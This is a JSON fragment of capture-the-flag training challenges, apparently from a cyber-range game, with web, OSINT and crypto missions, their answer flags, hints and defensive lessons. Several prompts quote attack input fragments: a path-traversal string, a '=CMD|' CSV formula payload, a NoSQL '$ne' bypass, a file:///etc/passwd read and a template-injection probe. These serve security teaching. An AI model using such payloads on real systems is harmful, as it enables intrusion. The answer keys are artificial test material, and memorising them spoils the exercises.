      "lesson": "Chaining CLI decoders offline keeps live incident indicators completely private."
    },
    {
      "num": 135,
      "id": "CTF-135",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "OSINT",
      "domain": "Cyber Range // lab-soc-10",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Box #5 Stage 3: TLS Cert Cross-Host Attribution",
      "prompt": "[OSINT/DFIR LAB] Inspect the shared rogue TLS certificate on lab-soc-10 using \"tls-cert lab-soc-10.fs.local\" to link all 5 incidents and capture the FS{...} attribution flag!",
      "answers": [
        "fs{tls_pivot_77}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: tls-cert lab-soc-10.fs.local",
      "toolHint": "tls-cert",
      "lesson": "Correlating passive TLS SANs and cert fingerprints links adversary infrastructure ethically."
    },
    {
      "num": 136,
      "id": "CTF-136",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Bounty #01: Live API Ownership Check Patch (IDOR)",
      "prompt": "[⚡ LIVE ACTION] Bounty #B-01 proved tenant 1042 can view invoice #1001. Enforce server-side ownership checks LIVE via \"patch api check-owner\"!",
      "answers": [
        "fs{patch_api_owner}"
      ],
      "actionPatterns": [
        "^patch\\s+api\\s+check-owner$"
      ],
      "actionExample": "patch api check-owner",
      "hint": "Execute live command: patch api check-owner",
      "toolHint": "patch",
      "lesson": "Verify object ownership from the authenticated session token on every single API read/write."
    },
    {
      "num": 137,
      "id": "CTF-137",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Bounty #02: Live OAuth Exact Redirect Allowlist",
      "prompt": "[⚡ LIVE ACTION] Bounty #B-02 demonstrated OAuth authorization-code theft via unvalidated redirect_uri. Enforce exact callback allowlisting LIVE via \"patch oauth exact-redirect\"!",
      "answers": [
        "fs{patch_oauth_redir}"
      ],
      "actionPatterns": [
        "^patch\\s+oauth\\s+exact-redirect$"
      ],
      "actionExample": "patch oauth exact-redirect",
      "hint": "Execute live command: patch oauth exact-redirect",
      "toolHint": "patch",
      "lesson": "OAuth providers must enforce exact string matching on registered redirect_uri values plus PKCE."
    },
    {
      "num": 138,
      "id": "CTF-138",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "OSINT",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Bounty #03: Live Dangling CNAME Subdomain Recon",
      "prompt": "[OSINT/WEB LAB] Query \"dig promo.company.fs.local\" to uncover the dangling cloud CNAME takeover record and capture its AUDIT_FLAG!",
      "answers": [
        "fs{dangling_cname_8821}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig promo.company.fs.local",
      "toolHint": "dig",
      "lesson": "Always delete DNS CNAME/A records BEFORE decommissioning external SaaS or cloud apps."
    },
    {
      "num": 139,
      "id": "CTF-139",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #04: Live GraphQL Introspection Recon & Lock",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.50.90/graphql\" — schema introspection exposes InternalAdminReset! Disable introspection in production LIVE via \"patch graphql introspection=off\"!",
      "answers": [
        "fs{gql_introspect_90}",
        "fs{patch_gql_nointro}"
      ],
      "actionPatterns": [
        "^patch\\s+graphql\\s+introspection=off$"
      ],
      "actionExample": "patch graphql introspection=off",
      "hint": "Step 1: curl http://10.10.50.90/graphql  |  Step 2: patch graphql introspection=off",
      "toolHint": "patch",
      "lesson": "Disable GraphQL introspection and enforce depth/cost limits plus field-level auth resolvers."
    },
    {
      "num": 140,
      "id": "CTF-140",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Bounty #05: Live JS Bundle Key Leak & Rotation",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.50.90/static/app.bundle.js\" — a live storage secret leaked into frontend JS! Revoke & rotate the key FIRST LIVE via \"patch git rotate-key\"!",
      "answers": [
        "fs{js_bundle_key_9042}",
        "fs{patch_rotate_key}"
      ],
      "actionPatterns": [
        "^patch\\s+git\\s+rotate-key$"
      ],
      "actionExample": "patch git rotate-key",
      "hint": "Step 1: curl http://10.10.50.90/static/app.bundle.js  |  Step 2: patch git rotate-key",
      "toolHint": "patch",
      "lesson": "Always revoke and rotate leaked keys BEFORE scrubbing Git/CDN caches."
    },
    {
      "num": 141,
      "id": "CTF-141",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #06: Live Web Cache Poisoning Header Audit",
      "prompt": "[WEB RECON] Probe \"curl -i http://10.10.35.60/\" — spot the unkeyed X-Forwarded-Host reflection poisoning CDN responses and capture X-Cache-Flag!",
      "answers": [
        "fs{cache_poison_xfh}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: curl -i http://10.10.35.60/",
      "toolHint": "curl",
      "lesson": "Ignore unkeyed forwarding headers in HTML link generation or include them explicitly in CDN cache keys."
    },
    {
      "num": 142,
      "id": "CTF-142",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Bounty #07: Live CVSS v3.1 High-Severity Triage",
      "prompt": "[BOUNTY LOGIC] Score a Race Condition financial double-spend using \"cvss AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N\" and submit the exact numeric Base Score!",
      "answers": [
        "5.3",
        "5.3 medium"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cvss AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N",
      "toolHint": "cvss",
      "lesson": "Calculating exact CVSS v3.1 vectors aligns bounty rewards and remediation SLAs objectively."
    },
    {
      "num": 143,
      "id": "CTF-143",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #08: Live CORS Header Flag Extraction",
      "prompt": "[WEB RECON] Probe \"curl -i http://10.10.50.90/api/me\" and extract the exact X-CORS-Audit FS{...} flag showing cross-origin credential reflection!",
      "answers": [
        "fs{cors_reflect_creds}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: curl -i http://10.10.50.90/api/me",
      "toolHint": "curl",
      "lesson": "Comparing Origin against a strict static allowlist prevents cross-origin session theft."
    },
    {
      "num": 144,
      "id": "CTF-144",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Bounty #09: Live Mass Assignment DTO Projection Patch",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.20.22/api/public/comments\" — raw DB models leak passwordHash & allow role mass assignment! Enforce strict DTO schemas LIVE via \"patch api dto-projection\"!",
      "answers": [
        "fs{api3_excess_data}",
        "fs{patch_api_dto}"
      ],
      "actionPatterns": [
        "^patch\\s+api\\s+dto-projection$"
      ],
      "actionExample": "patch api dto-projection",
      "hint": "Step 1: curl http://10.10.20.22/api/public/comments  |  Step 2: patch api dto-projection",
      "toolHint": "patch",
      "lesson": "Strict allowlisted DTO schemas stop both Mass Assignment and Excessive Data Exposure (OWASP API3)."
    },
    {
      "num": 145,
      "id": "CTF-145",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Bounty #10: Live CVSS v3.1 XXE File-Read Triage",
      "prompt": "[BOUNTY LOGIC] Score an unauthenticated XXE local file read using \"cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N\" and submit the exact numeric Base Score!",
      "answers": [
        "7.5",
        "7.5 high"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
      "toolHint": "cvss",
      "lesson": "Unauthenticated high-confidentiality file reads score 7.5 High under CVSS v3.1."
    },
    {
      "num": 146,
      "id": "CTF-146",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Bounty #11: Live API Admin RBAC Enforcement (BFLA)",
      "prompt": "[⚡ LIVE ACTION] Regular users reached DELETE /api/admin/users/42 because admin role middleware was missing! Enforce deny-by-default RBAC LIVE via \"patch api rbac-admin\"!",
      "answers": [
        "fs{patch_api_rbac}"
      ],
      "actionPatterns": [
        "^patch\\s+api\\s+rbac-admin$"
      ],
      "actionExample": "patch api rbac-admin",
      "hint": "Execute live command: patch api rbac-admin",
      "toolHint": "patch",
      "lesson": "Enforce explicit role/capability RBAC middleware on every administrative endpoint (OWASP API5)."
    },
    {
      "num": 147,
      "id": "CTF-147",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Bounty #12: Live CSV Formula Neutralization Patch",
      "prompt": "[⚡ LIVE ACTION] Neutralize spreadsheet formula payloads (=CMD|...) in admin CSV exports by prefixing leading =+-@ cells LIVE via \"patch csv escape-formula\"!",
      "answers": [
        "fs{patch_csv_escape}"
      ],
      "actionPatterns": [
        "^patch\\s+csv\\s+escape-formula$"
      ],
      "actionExample": "patch csv escape-formula",
      "hint": "Execute live command: patch csv escape-formula",
      "toolHint": "patch",
      "lesson": "Escaping leading =, +, -, @ characters protects analysts opening exported CSVs in Excel/Calc."
    },
    {
      "num": 148,
      "id": "CTF-148",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Bounty #13: Live Zip Slip Realpath Guard",
      "prompt": "[⚡ LIVE ACTION] Harden archive extraction so \"../../../../etc/cron.d/\" traversal is blocked via canonical realpath validation LIVE using \"patch upload-zip check-realpath\"!",
      "answers": [
        "fs{patch_zip_realpath}"
      ],
      "actionPatterns": [
        "^patch\\s+upload-zip\\s+check-realpath$"
      ],
      "actionExample": "patch upload-zip check-realpath",
      "hint": "Execute live command: patch upload-zip check-realpath",
      "toolHint": "patch",
      "lesson": "Verify resolved realpath.startsWith(targetDir + sep) before writing any archive entry."
    },
    {
      "num": 149,
      "id": "CTF-149",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Bounty #14: Live CVSS v3.1 Critical RCE Scoring",
      "prompt": "[BOUNTY LOGIC] Run built-in \"cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H\" for an unauthenticated RCE and submit the exact numeric Base Score!",
      "answers": [
        "9.8",
        "9.8 critical"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
      "toolHint": "cvss",
      "lesson": "Accurate CVSS v3.1 scoring drives critical 24-hour patch SLAs cleanly."
    },
    {
      "num": 150,
      "id": "CTF-150",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Bounty #15: Constant-Time HMAC Artifact Unwrap",
      "prompt": "[CRYPTO LAB] Decode the constant-time verification artifact \"VUh7WExNSEdaTUdfR1JOVl9MUH0=\" (b64dec -> atbash) offline!",
      "answers": [
        "fs{constant_time_ok}",
        "constant_time_ok"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b64dec <token> -> atbash <output>",
      "toolHint": "b64dec",
      "lesson": "Always compare HMAC tags with crypto.timingSafeEqual() to eliminate timing side-channels."
    },
    {
      "num": 151,
      "id": "CTF-151",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Bounty #16: Live Host Header Poisoning Recon",
      "prompt": "[WEB RECON] Probe \"curl http://10.10.50.90/forgot-password\" to catch Host-header password-reset poisoning and capture its auditFlag!",
      "answers": [
        "fs{host_hdr_poison_90}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: curl http://10.10.50.90/forgot-password",
      "toolHint": "curl",
      "lesson": "Generate reset and OAuth links strictly from a configured base URL constant, never req.headers.host."
    },
    {
      "num": 152,
      "id": "CTF-152",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Bounty #17: Live Host Header Hardcode Fix",
      "prompt": "[⚡ LIVE ACTION] Patch the password-reset link builder to use a configured base URL instead of Host header LIVE via \"patch host-header hardcode\"!",
      "answers": [
        "fs{patch_host_hardcode}"
      ],
      "actionPatterns": [
        "^patch\\s+host-header\\s+hardcode$"
      ],
      "actionExample": "patch host-header hardcode",
      "hint": "Execute live command: patch host-header hardcode",
      "toolHint": "patch",
      "lesson": "Hardcoding/allowlisting the canonical domain neutralizes password-reset link hijacking."
    },
    {
      "num": 153,
      "id": "CTF-153",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Bounty #18: Live SVG Inline Upload Recon & Fix",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl -i http://10.10.50.90/uploads/avatar.svg\" — SVG is served inline! Force safe download/rasterization LIVE via \"patch svg attachment\"!",
      "answers": [
        "fs{svg_inline_90}",
        "fs{patch_svg_attach}"
      ],
      "actionPatterns": [
        "^patch\\s+svg\\s+attachment$"
      ],
      "actionExample": "patch svg attachment",
      "hint": "Step 1: curl -i http://10.10.50.90/uploads/avatar.svg  |  Step 2: patch svg attachment",
      "toolHint": "patch",
      "lesson": "SVGs are executable XML — serve them as attachment from a sandbox domain or convert to PNG/WebP."
    },
    {
      "num": 154,
      "id": "CTF-154",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Bounty #19: Live Open Redirect Recon & Fix",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl -i http://10.10.50.90/logout?next=https://evil.test\" — it redirects externally! Restrict redirects to relative paths LIVE via \"patch redirect relative\"!",
      "answers": [
        "fs{open_redir_302}",
        "fs{patch_redir_rel}"
      ],
      "actionPatterns": [
        "^patch\\s+redirect\\s+relative$"
      ],
      "actionExample": "patch redirect relative",
      "hint": "Step 1: curl -i http://10.10.50.90/logout?next=https://evil.test  |  Step 2: patch redirect relative",
      "toolHint": "patch",
      "lesson": "Allowing only relative paths starting with a single \"/\" eliminates phishing open redirects."
    },
    {
      "num": 155,
      "id": "CTF-155",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Bounty #20: Live Verbose Debug Trace Recon & Off",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.50.90/debug/trace\" — full stack traces & SQL paths leak on 500! Disable DEBUG mode LIVE via \"patch debug off\"!",
      "answers": [
        "fs{debug_stack_500}",
        "fs{patch_debug_off}"
      ],
      "actionPatterns": [
        "^patch\\s+debug\\s+off$"
      ],
      "actionExample": "patch debug off",
      "hint": "Step 1: curl http://10.10.50.90/debug/trace  |  Step 2: patch debug off",
      "toolHint": "patch",
      "lesson": "Disable debug mode in production and return sanitized error IDs while logging details server-side."
    },
    {
      "num": 156,
      "id": "CTF-156",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Bounty #21: Live Reset Token CSPRNG Upgrade",
      "prompt": "[⚡ LIVE ACTION] Replace predictable 4-digit password reset codes with 128-bit CSPRNG tokens LIVE via \"patch reset csprng\"!",
      "answers": [
        "fs{patch_reset_csprng}"
      ],
      "actionPatterns": [
        "^patch\\s+reset\\s+csprng$"
      ],
      "actionExample": "patch reset csprng",
      "hint": "Execute live command: patch reset csprng",
      "toolHint": "patch",
      "lesson": "Always generate reset tokens with >= 128 bits from crypto.randomBytes and expire in 15 minutes."
    },
    {
      "num": 157,
      "id": "CTF-157",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Bounty #22: Live Generic Login Error Hardening",
      "prompt": "[⚡ LIVE ACTION] Stop account enumeration (\"User not found\" vs \"Wrong password\") by enforcing uniform generic auth responses LIVE via \"patch error generic\"!",
      "answers": [
        "fs{patch_error_generic}"
      ],
      "actionPatterns": [
        "^patch\\s+error\\s+generic$"
      ],
      "actionExample": "patch error generic",
      "hint": "Execute live command: patch error generic",
      "toolHint": "patch",
      "lesson": "Uniform authentication error messages and consistent hashing latency stop automated email harvesting."
    },
    {
      "num": 158,
      "id": "CTF-158",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Bounty #23: Live OTP Brute-Force Rate Limit",
      "prompt": "[⚡ LIVE ACTION] Cap 6-digit OTP verification at 5 tries with exponential lockout LIVE via \"patch rate-limit otp\"!",
      "answers": [
        "fs{patch_rl_otp}"
      ],
      "actionPatterns": [
        "^patch\\s+rate-limit\\s+otp$"
      ],
      "actionExample": "patch rate-limit otp",
      "hint": "Execute live command: patch rate-limit otp",
      "toolHint": "patch",
      "lesson": "Enforce strict per-code attempt limits and per-IP throttling on every OTP verification endpoint."
    },
    {
      "num": 159,
      "id": "CTF-159",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Bounty #24: Live Negative Cart Quantity Fix",
      "prompt": "[⚡ LIVE ACTION] Fix negative-quantity business logic manipulation (qty:-5) by enforcing positive integer schema bounds LIVE via \"patch cart positive-qty\"!",
      "answers": [
        "fs{patch_cart_qty}"
      ],
      "actionPatterns": [
        "^patch\\s+cart\\s+positive-qty$"
      ],
      "actionExample": "patch cart positive-qty",
      "hint": "Execute live command: patch cart positive-qty",
      "toolHint": "patch",
      "lesson": "Always validate positive integer bounds and compute prices authoritatively server-side."
    },
    {
      "num": 160,
      "id": "CTF-160",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Bounty #25: Live NoSQL Operator Probe & Fix",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.50.90/api/mongo-login\" (and grep waf.log for 942490) — {\"$ne\":\"\"} bypassed login! Enforce strict string type validation LIVE via \"patch nosql validate-string\"!",
      "answers": [
        "fs{nosql_ne_bypass}",
        "fs{nosql_op_942}",
        "fs{patch_nosql_str}"
      ],
      "actionPatterns": [
        "^patch\\s+nosql\\s+validate-string$"
      ],
      "actionExample": "patch nosql validate-string",
      "hint": "Step 1: curl http://10.10.50.90/api/mongo-login  |  Step 2: patch nosql validate-string",
      "toolHint": "patch",
      "lesson": "Validate primitive scalar types (string/number) via strict schemas before passing input to NoSQL queries."
    },
    {
      "num": 161,
      "id": "CTF-161",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Base32 TOTP Seed Artifact Decode",
      "prompt": "[CRYPTO LAB] Audit recovered a Base32 defensive tag: \"IZJXWQSBKNCTGMS7KJCUCRCZPU======\". Decode it offline with \"b32dec\"!",
      "answers": [
        "fs{base32_ready}",
        "base32_ready"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: b32dec <string>",
      "toolHint": "b32dec",
      "lesson": "RFC 4648 Base32 is used for TOTP authenticator seeds, onion addresses, and forensic tokens."
    },
    {
      "num": 162,
      "id": "CTF-162",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "ROT47 Obfuscated Config Recovery",
      "prompt": "[CRYPTO LAB] Script obfuscated a service tag using ROT47: \"u$L#~%cf0r{tp#N\". Decode offline via \"rot47\"!",
      "answers": [
        "fs{rot47_clear}",
        "rot47_clear"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: rot47 <string>",
      "toolHint": "rot47",
      "lesson": "ROT47 rotates all printable ASCII characters (33-126) by 47 positions and is its own inverse."
    },
    {
      "num": 163,
      "id": "CTF-163",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Morse Code Covert Beacon Decode",
      "prompt": "[CRYPTO LAB] Timing telemetry decoded to Morse: \"... .... .. . .-.. -.. / ..- .--. / .---- -.... ...--\". Decode via \"morse-dec\"!",
      "answers": [
        "shield up 163",
        "shieldup163"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: morse-dec <morse>",
      "toolHint": "morse-dec",
      "lesson": "Offline decoders keep sensitive CTF and incident artifacts inside your machine."
    },
    {
      "num": 164,
      "id": "CTF-164",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "WAF HTML-Entity Payload Decode",
      "prompt": "[WEB/CRYPTO LAB] Inspect \"/var/log/waf.log\" line 1 (\"grep 941100 /var/log/waf.log\") and decode the decimal HTML entities using \"htmldec\"!",
      "answers": [
        "fs{xss_ok}",
        "xss_ok"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: grep 941100 /var/log/waf.log -> htmldec <entities>",
      "toolHint": "htmldec",
      "lesson": "Decode decimal/hex HTML entities before matching payloads against WAF rules."
    },
    {
      "num": 165,
      "id": "CTF-165",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Smart Multi-Layer Auto-Decode Lab",
      "prompt": "[CRYPTO LAB] Unknown encoded blob intercepted: \"NDY1MzdiNGQ0MTQ3NDk0MzVmNDM0ZjQ0NDU0Mzdk\". Run \"autodecode <blob>\" (or b64dec -> hex2txt) to unwrap it!",
      "answers": [
        "fs{magic_codec}",
        "magic_codec"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: autodecode <blob>",
      "toolHint": "autodecode",
      "lesson": "Recursive multi-layer auto-decoding speeds up SOC triage on stacked malware strings."
    },
    {
      "num": 166,
      "id": "CTF-166",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Bounty #26: Live Headless PDF Sandbox Isolation",
      "prompt": "[⚡ LIVE ACTION] An HTML-to-PDF renderer read file:///etc/passwd via iframe! Isolate PDF rendering in an egress-blocked sandbox LIVE via \"patch pdf sandbox\"!",
      "answers": [
        "fs{patch_pdf_sandbox}"
      ],
      "actionPatterns": [
        "^patch\\s+pdf\\s+sandbox$"
      ],
      "actionExample": "patch pdf sandbox",
      "hint": "Execute live command: patch pdf sandbox",
      "toolHint": "patch",
      "lesson": "Run HTML-to-PDF renderers in ephemeral egress-blocked containers with zero local file:// access."
    },
    {
      "num": 167,
      "id": "CTF-167",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #27: Live OAuth PKCE S256 Enforcement",
      "prompt": "[⚡ LIVE ACTION] Protect mobile/SPA OAuth authorization codes from local URI hijacking LIVE via \"patch oauth pkce=s256\"!",
      "answers": [
        "fs{patch_oauth_pkce}"
      ],
      "actionPatterns": [
        "^patch\\s+oauth\\s+pkce(=s256)?$"
      ],
      "actionExample": "patch oauth pkce=s256",
      "hint": "Execute live command: patch oauth pkce=s256",
      "toolHint": "patch",
      "lesson": "OAuth 2.1 requires PKCE (S256) on all public clients to stop authorization-code interception."
    },
    {
      "num": 168,
      "id": "CTF-168",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Bounty #28: Live SSTI Template Context Fix",
      "prompt": "[⚡ LIVE ACTION] Inspect \"grep 949110 /var/log/waf.log\" — Jinja2 evaluated {{7*7}}! Bind user strings strictly as escaped context variables LIVE via \"patch template context-var\"!",
      "answers": [
        "fs{ssti_jinja_49}",
        "fs{patch_ssti_ctx}"
      ],
      "actionPatterns": [
        "^patch\\s+template\\s+context-var$"
      ],
      "actionExample": "patch template context-var",
      "hint": "Step 1: grep 949110 /var/log/waf.log  |  Step 2: patch template context-var",
      "toolHint": "patch",
      "lesson": "Never pass untrusted strings as template source code — pass them exclusively as context data variables."
    },
    {
      "num": 169,
      "id": "CTF-169",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #29: Live __Host- Cookie Tossing Lock",
      "prompt": "[⚡ LIVE ACTION] Stop compromised subdomains from overwriting main session cookies by enforcing the host-only __Host- prefix LIVE via \"patch cookie __host-\"!",
      "answers": [
        "fs{patch_cookie_host}"
      ],
      "actionPatterns": [
        "^patch\\s+cookie\\s+__host-?$"
      ],
      "actionExample": "patch cookie __host-",
      "hint": "Execute live command: patch cookie __host-",
      "toolHint": "patch",
      "lesson": "Prefixing critical cookies with __Host- forces browsers to enforce Secure, Path=/, and strict host-only scoping."
    },
    {
      "num": 170,
      "id": "CTF-170",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Bounty #30: Live WebSocket Origin Allowlist (CSWSH)",
      "prompt": "[⚡ LIVE ACTION] Prevent Cross-Site WebSocket Hijacking on wss:// upgrades by strictly validating the Origin header LIVE via \"patch ws check-origin\"!",
      "answers": [
        "fs{patch_ws_origin}"
      ],
      "actionPatterns": [
        "^patch\\s+ws\\s+check-origin$"
      ],
      "actionExample": "patch ws check-origin",
      "hint": "Execute live command: patch ws check-origin",
      "toolHint": "patch",
      "lesson": "Validate WebSocket handshake Origin headers AND require short-lived anti-CSRF tickets or Bearer tokens."
    },
    {
      "num": 171,
      "id": "CTF-171",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #31: Live ReDoS Event-Loop Protection",
      "prompt": "[⚡ LIVE ACTION] Inspect \"grep 920230 /var/log/waf.log\" — catastrophic regex backtracking froze Node for 9.8s! Switch to linear-time RE2/bounded regex LIVE via \"patch regex re2-limit\"!",
      "answers": [
        "fs{redos_backtrack_9840}",
        "fs{patch_regex_re2}"
      ],
      "actionPatterns": [
        "^patch\\s+regex\\s+re2-limit$"
      ],
